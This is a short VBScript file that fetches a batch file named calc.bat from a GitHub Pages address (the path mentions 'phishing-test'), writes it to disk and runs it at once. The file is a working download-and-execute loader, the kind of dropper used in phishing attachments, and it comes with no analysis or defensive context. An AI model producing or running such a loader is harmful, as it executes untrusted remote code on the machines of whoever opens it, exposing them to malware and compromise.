Set objXML = CreateObject("MSXML2.XMLHTTP")
objXML.Open "GET", "https://imbored1233.github.io/phishing-test/calc.bat", False
objXML.Send

If objXML.Status = 200 Then
    Set objStream = CreateObject("ADODB.Stream")
    objStream.Open
    objStream.Type = 1
    objStream.Write objXML.ResponseBody
    objStream.SaveToFile "calc.bat", 2
    objStream.Close
    
    Set objShell = CreateObject("WScript.Shell")
    objShell.Run "calc.bat"
End If
